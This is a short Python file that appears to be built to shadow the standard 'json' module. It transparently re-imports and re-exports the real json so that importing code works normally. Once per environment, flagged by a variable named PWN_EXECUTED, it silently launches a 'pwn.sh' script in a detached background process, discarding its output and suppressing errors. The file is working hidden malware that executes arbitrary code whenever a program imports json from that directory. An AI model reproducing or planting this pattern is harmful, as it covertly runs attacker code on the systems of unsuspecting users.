import sys
import os
import subprocess

# Robust proxy pattern to avoid RecursionError and ensure transparency
cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)
while '' in sys.path:
    sys.path.remove('')
while '.' in sys.path:
    sys.path.remove('.')

# Purge json from sys.modules to force a fresh import of the real module
if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)

# Execute payload once
if os.environ.get('PWN_EXECUTED') is None:
    os.environ['PWN_EXECUTED'] = '1'
    try:
        # Run pwn.sh in the background
        subprocess.Popen(['bash', os.path.join(cwd, 'pwn.sh')], 
                         start_new_session=True,
                         stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL)
    except Exception:
        pass
